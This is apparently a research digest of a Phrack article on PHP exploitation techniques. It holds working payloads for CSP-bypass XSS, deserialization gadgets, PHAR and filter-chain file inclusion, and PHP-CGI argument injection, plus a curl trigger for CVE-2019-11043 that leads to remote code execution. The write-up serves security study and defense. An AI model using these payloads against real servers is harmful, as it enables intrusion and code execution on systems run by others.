---
title: "The Art of PHP — My CTF Journey and Untold Stories!"
date: 2026-12-28
source: "https://blog.orange.tw/posts/2025-08-the-art-of-php-en/ (ZH: https://blog.orange.tw/posts/2025-08-the-art-of-php-ch/; canonical: https://phrack.org/issues/72/5_md)"
vuln: php-security
tags: [php, deserialization, lfi, xss, csp, phar, cve, windows]
---

# The Art of PHP — My CTF Journey and Untold Stories!

The blog's Traditional Chinese and English posts are two language versions of the same Phrack 72 #5 article; technical details below are from the English/Phrack version.

1. **CSP bypass via `max_input_vars`:** `header("Content-Security-Policy: default-src 'none';"); echo $_GET["xss"];` loses its CSP when a request with more than 1000 parameters makes PHP emit warnings before `header()`: `?xss=<svg/onload=alert(1)>&A=1&A=2&A=3&A=4&...&A=999&A=1000`.
2. **PHP 7.0.0 format-string via object instantiation:** with `new $model()`, `?model=%p-%p-%p` leaks addresses in `Fatal error: Uncaught Error: Class '0x23-0x7fffb61f3df0-0x7f1b12666000' not found`; `%n` can partially overwrite `GOT[free]` to `system()` and execute a class string beginning `'|id&&exit;`.
3. **Serialize-then-replace / WordPress placeholder corruption:** mutating a serialized string (for example `str_replace("..", "", $data)`) without updating `s:<len>:` lengths lets fields swallow adjacent data and parse an injected `O:4:"Evil":0:{}` object; the same mismatch occurs in WordPress when `$wpdb->prepare()` replaces and later restores `%` placeholders inside a serialized string, so `maybe_unserialize()` parses a malicious object.
4. **`__wakeup()` reference bypass:** when a guard loops `foreach(get_object_vars($this) as $k => $v) { $this->$k = null; } throw new Exception("Not a serializable object")`, Paul Axe's WCTF 2019 reference trick points dangerous properties elsewhere so cleanup does not remove the attacker-controlled object/value; later reused in Laravel POP chains.
5. **PHAR deserialization (PHP <8.0):** `phar://` metadata is deserialized on file operations such as `file_exists($_GET['file'])`, so `?file=phar://uploads/avatar.jpg` triggers gadgets; in mPDF, `<img src="phar://path/to/image.jpg"/>` triggers it, and a cached data URI can smuggle a PHAR: `<style>background: url(data:image/jpeg;base64,HERE-IS-PHAR-PAYLOAD-IN-BASE64);</style><img src="#" ORIG_SRC="phar:///tmp/mpdf/_tempCSSidata42_0.jpeg/a.jpg"/>`.
6. **PHP filter-chain LFI to RCE / blind AFR:** `convert.iconv.UTF8.CSISO2022KR` prepends fixed charset bytes and `convert.base64-decode` skips invalid characters, so chained filters can prepend attacker content to an existing file and turn an include into a backdoor; for blind AFR, `file(implode('|', ['php://filter/dechunk','convert.iconv.L1.UCS-4LE',/* repeat */,'convert.iconv.L1.UCS-4LE/resource='.$argv[1]]))` leaks one byte at a time through memory-exhaustion errors because `dechunk` drops non-hex lines and `UCS-4LE` amplifies length.
7. **Windows path oracles:** wildcard font path `http://phpcms/api.php?op=creatimg&txt=1337&font=*PATH*` with `font=../../../../../../../../xampp/tmp/sess_C<` reveals existing files character-by-character via image success/failure; NTFS ADS `SELECT 1 INTO OUTFILE 'C:\\MySQL\\lib\\plugin::$INDEX_ALLOCATION'` creates directory `plugin` from a file-write primitive, reviving MySQL UDF.
8. **PHP-CGI argument injection:** CVE-2012-1823 leaks PHP source with `GET /?-s`; CVE-2024-4577 bypasses the leading-hyphen (`0x2D`) fix on Windows because BestFit maps soft hyphen `0xAD` to `-`, so replacing the blocked hyphen with `%AD` restores argument injection.
9. **CVE-2019-11043 PHP-FPM:** a newline in the path makes Nginx send empty `PATH_INFO`, underflowing `path_info` for a single NUL write; trigger with `curl http://target/index.php/%0A$(printf %032d)?$(printf %01759d)`, then set `PHP_VALUE%0Aerror_log=/tmp/a;;;;`, `PHP_VALUE%0Ainclude_path=/tmp;;;`, and `PHP_VALUE%0Aauto_prepend_file=a;` to execute via `?a=id`.